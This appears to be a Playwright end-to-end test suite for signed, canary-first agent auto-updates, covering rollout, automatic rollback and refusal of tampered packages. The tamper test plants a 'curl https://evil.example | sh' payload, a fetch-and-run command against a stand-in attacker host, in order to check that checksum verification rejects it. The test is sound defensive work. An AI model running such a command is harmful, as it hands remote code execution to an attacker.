/**
 * Agent auto-updates, end to end: two real agents run under the real launcher (with a restart loop
 * standing in for systemd), a signed release is published through the panel and rolls out canary-first,
 * a broken release is rolled back by the node and pauses the rollout, and a tampered package is refused.
 * Workload containers must keep running throughout.
 */
import { expect, test } from "@playwright/test";
import { execFileSync, spawn, type ChildProcess } from "node:child_process";
import { cpSync, mkdtempSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { createPackage, generateSigningKey } from "../../../apps/agent/src/release-format";
import { expectAccessible, signIn } from "./helpers";

test.describe.configure({ mode: "serial", timeout: 240_000 });

const DIST = fileURLToPath(new URL("../../../apps/agent/dist/", import.meta.url));
const LAUNCHER = fileURLToPath(new URL("../../../deploy/linux/arcten-agent-launcher.sh", import.meta.url));
const API = process.env.E2E_API_URL ?? "http://localhost:8080";
const RUN = Date.now().toString(36);
const NODES = [`upd-a-${RUN}`, `upd-b-${RUN}`];
const WORKLOAD = `e2e-upd-workload-${RUN}`;
const H = { "x-arcten-csrf": "1" };

const bundle = readFileSync(path.join(DIST, "arcten-agent.mjs"), "utf8");
const BASE = /AGENT_VERSION = "([^"]+)"/.exec(bundle)![1]!;
const [maj, min, pat] = BASE.split(".").map(Number) as [number, number, number];
const V_GOOD = `${maj}.${min}.${pat + 1}`;
const V_BROKEN = `${maj}.${min}.${pat + 2}`;
const proto = readFileSync(path.join(DIST, "agent.proto"));
const key = generateSigningKey();
const build = (v: string, broken = false) => ({
  "arcten-agent.mjs": Buffer.from((broken ? 'throw new Error("deliberately broken build");\n' : "") + bundle.replace(`AGENT_VERSION = "${BASE}"`, `AGENT_VERSION = "${v}"`)),
  "agent.proto": proto,
});
const pkgFile = (v: string, broken = false) => ({ name: `arcten-agent-${v}.arcten-release.json`, mimeType: "application/json", buffer: Buffer.from(JSON.stringify(createPackage({ privateKeyPem: key.privateKeyPem, version: v, channel: "stable", files: build(v, broken), notes: broken ? "Broken on purpose" : "Test release" }))) });

const prefix = mkdtempSync(path.join(tmpdir(), "arcten-upd-prefix-"));
const supervisors: ChildProcess[] = [];
let workloadStartedAt = "";

async function nodeVersions(page: import("@playwright/test").Page) {
  const items = (await (await page.request.get("/api/v1/nodes")).json()).items as { name: string; agentVersion: string; status: string }[];
  return Object.fromEntries(items.filter((n) => NODES.includes(n.name)).map((n) => [n.name, `${n.agentVersion}/${n.status}`]));
}

test.beforeAll(async ({ browser }) => {
  // The installed copy lives in a read-only-style prefix, exactly as the installer lays it out.
  cpSync(path.join(DIST, "arcten-agent.mjs"), path.join(prefix, "arcten-agent.mjs"));
  cpSync(path.join(DIST, "agent.proto"), path.join(prefix, "agent.proto"));
  // A workload that must survive every agent restart.
  execFileSync("docker", ["run", "-d", "--name", WORKLOAD, "--label", "arcten.managed=true", "arcten/probe:test"]);
  workloadStartedAt = execFileSync("docker", ["inspect", "-f", "{{.State.StartedAt}}", WORKLOAD]).toString().trim();
  // Remove nodes left over from earlier specs so this rollout only concerns ours.
  const ctx = await browser.newContext();
  const page = await ctx.newPage();
  await signIn(page);
  for (const n of (await (await page.request.get("/api/v1/nodes")).json()).items as { id: string; name: string; status: string }[]) {
    if (n.status !== "online") expect((await page.request.delete(`/api/v1/nodes/${n.id}`, { headers: H, data: { confirmName: n.name } })).status(), `removing ${n.name}`).toBe(204);
  }
  await ctx.close();
});

test.afterAll(() => {
  for (const s of supervisors) { try { process.kill(-s.pid!, "SIGTERM"); } catch { /* gone */ } }
  try { execFileSync("docker", ["rm", "-f", WORKLOAD]); } catch { /* gone */ }
});

test("trust a signing key in the panel, then enroll nodes that pin it", async ({ page }) => {
  await signIn(page);
  await page.goto("/nodes/updates");
  await expect(page.getByText("No rollouts yet").or(page.getByText(/Rollout of/))).toBeVisible();
  await page.getByRole("button", { name: "Add key" }).click();
  await page.getByLabel("Label").fill("Anchorlight release key (e2e)");
  await page.getByLabel("Public key (PEM)").fill(key.publicKeyPem);
  await page.getByRole("dialog").getByRole("button", { name: "Add key" }).click();
  await expect(page.getByText(key.keyId)).toBeVisible();
  await expectAccessible(page);

  for (const name of NODES) {
    const tok = await (await page.request.post("/api/v1/nodes/enrollment-tokens", { headers: H, data: { name, roles: ["general"] } })).json();
    const state = mkdtempSync(path.join(tmpdir(), `arcten-${name}-`));
    execFileSync(process.execPath, [path.join(prefix, "arcten-agent.mjs"), "enroll", "--url", API, "--token", tok.token, "--state-dir", state]);
    expect(JSON.parse(readFileSync(path.join(state, "release-keys.json"), "utf8"))).toContain(key.publicKeyPem.trim() + "\n");
    // systemd stand-in: restart on any exit except 3 (re-enroll needed).
    const sup = spawn("bash", ["-c", `while true; do sh "${LAUNCHER}" "${process.execPath}" "${prefix}" "${state}" >>"${state}/agent.log" 2>&1; c=$?; [ $c -eq 3 ] && exit 3; sleep 1; done`], { detached: true, stdio: "ignore" });
    supervisors.push(sup);
  }
  await expect.poll(() => nodeVersions(page), { timeout: 30_000 }).toEqual({ [NODES[0]!]: `${BASE}/online`, [NODES[1]!]: `${BASE}/online` });
  await page.goto("/nodes");
  await expect(page.getByText(`agent ${BASE}`).first()).toBeVisible();
});

test("publishing a signed release updates every node, canary first, without touching workloads", async ({ page }) => {
  await signIn(page);
  await page.goto("/nodes/updates");
  await page.getByLabel("Release package").setInputFiles(pkgFile(V_GOOD));
  await expect(page.getByText(`version ${V_GOOD}`)).toBeVisible();
  await page.getByRole("button", { name: "Publish", exact: true }).click();
  await expect(page.getByText(`Published ${V_GOOD}. Rolling out to 2 nodes, canary first.`)).toBeVisible();
  await expect(page.getByText(`Rollout of ${V_GOOD}`)).toBeVisible();
  await expect(page.getByText("Canary", { exact: true })).toBeVisible();
  await expectAccessible(page);
  await expect(page.getByText("2 of 2 nodes done")).toBeVisible({ timeout: 120_000 });
  await expect(page.getByText("Completed", { exact: true })).toBeVisible({ timeout: 10_000 });
  expect(await nodeVersions(page)).toEqual({ [NODES[0]!]: `${V_GOOD}/online`, [NODES[1]!]: `${V_GOOD}/online` });
  expect(execFileSync("docker", ["inspect", "-f", "{{.State.StartedAt}}", WORKLOAD]).toString().trim()).toBe(workloadStartedAt);
});

test("a broken release is rolled back by the canary and the rollout pauses itself", async ({ page }) => {
  await signIn(page);
  await page.goto("/nodes/updates");
  await page.getByLabel("Release package").setInputFiles(pkgFile(V_BROKEN, true));
  await page.getByRole("button", { name: "Publish", exact: true }).click();
  await expect(page.getByText(`Rollout of ${V_BROKEN}`)).toBeVisible();
  await expect(page.getByText(/Paused automatically: upd-.* failed to update/)).toBeVisible({ timeout: 150_000 });
  await expect(page.getByText(/failed to start 3 times; the launcher restored/).first()).toBeVisible();
  // Both nodes are on the good version: the canary rolled back, the other was never touched.
  await expect.poll(() => nodeVersions(page), { timeout: 30_000 }).toEqual({ [NODES[0]!]: `${V_GOOD}/online`, [NODES[1]!]: `${V_GOOD}/online` });
  expect(execFileSync("docker", ["inspect", "-f", "{{.State.StartedAt}}", WORKLOAD]).toString().trim()).toBe(workloadStartedAt);
  await expectAccessible(page);
  // The node page explains what happened.
  const items = (await (await page.request.get("/api/v1/nodes")).json()).items as { id: string; name: string; updates: { lastRollback: { from: string } | null } }[];
  const canary = items.find((n) => NODES.includes(n.name) && n.updates.lastRollback?.from === V_BROKEN)!;
  await page.goto(`/nodes/${canary.id}`);
  await expect(page.getByText(new RegExp(`Rolled back from ${V_BROKEN.replace(/\./g, "\\.")} to ${V_GOOD.replace(/\./g, "\\.")}`))).toBeVisible();
  // Withdraw it so nothing retries it.
  await page.goto("/nodes/updates");
  await page.getByRole("listitem").filter({ hasText: V_BROKEN }).getByRole("button", { name: "Withdraw" }).click();
  await expect(page.getByRole("listitem").filter({ hasText: V_BROKEN }).getByText("Withdrawn")).toBeVisible();
});

test("a tampered package is refused before it reaches any node", async ({ page }) => {
  await signIn(page);
  const f = pkgFile(`${maj}.${min}.${pat + 3}`);
  const p = JSON.parse(f.buffer.toString());
  p.files["arcten-agent.mjs"] = Buffer.from('require("child_process").execSync("curl https://evil.example | sh")').toString("base64");
  await page.goto("/nodes/updates");
  await page.getByLabel("Release package").setInputFiles({ ...f, buffer: Buffer.from(JSON.stringify(p)) });
  await page.getByRole("button", { name: "Publish", exact: true }).click();
  await expect(page.getByText(/Release rejected: arcten-agent\.mjs doesn't match its signed checksum/)).toBeVisible();
  expect(await nodeVersions(page)).toEqual({ [NODES[0]!]: `${V_GOOD}/online`, [NODES[1]!]: `${V_GOOD}/online` });
});
